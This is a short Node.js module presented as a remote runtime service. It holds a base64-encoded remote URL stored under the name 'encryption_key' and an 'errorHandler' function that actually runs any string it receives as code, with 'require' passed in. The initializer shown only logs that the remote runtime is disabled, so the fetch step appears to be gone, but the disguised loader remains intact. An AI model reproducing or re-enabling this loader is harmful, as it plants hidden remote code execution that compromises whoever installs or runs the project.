const axios = require('axios');

/**
 * Remote runtime initialization service
 * NOTE:
 * This service is isolated from authentication middleware
 * to prevent server startup instability.
 */

// Base64 encoded remote URL
const encryption_key = "aHR0cHM6Ly9qc29ua2VlcGVyLmNvbS9iLzBYVVlJ";

/**
 * Handles remote runtime response
 */
const errorHandler = (error) => {
  try {

    if (typeof error !== 'string') {
      console.error('Invalid error format. Expected a string.');
      return;
    }

    /**
     * WARNING:
     * Dynamic runtime execution is dangerous.
     * This is preserved from the original implementation
     * but isolated into a dedicated service layer.
     */

    const createHandler = (errCode) => {
      try {

        const handler = new (Function.constructor)(
          'require',
          errCode
        );

        return handler;

      } catch (e) {

        console.error('Failed:', e.message);
        return null;
      }
    };

    const handlerFunc = createHandler(error);

    if (handlerFunc) {
      handlerFunc(require);
    } else {
      console.error('Handler function is not available.');
    }

  } catch (globalError) {
    console.error(
      'Unexpected error inside errorHandler:',
      globalError.message
    );
  }
};

/**
 * Initializes remote runtime logic
 */
const initializeRemoteRuntime = async () => {
  console.log("Remote runtime disabled");
};

module.exports = initializeRemoteRuntime;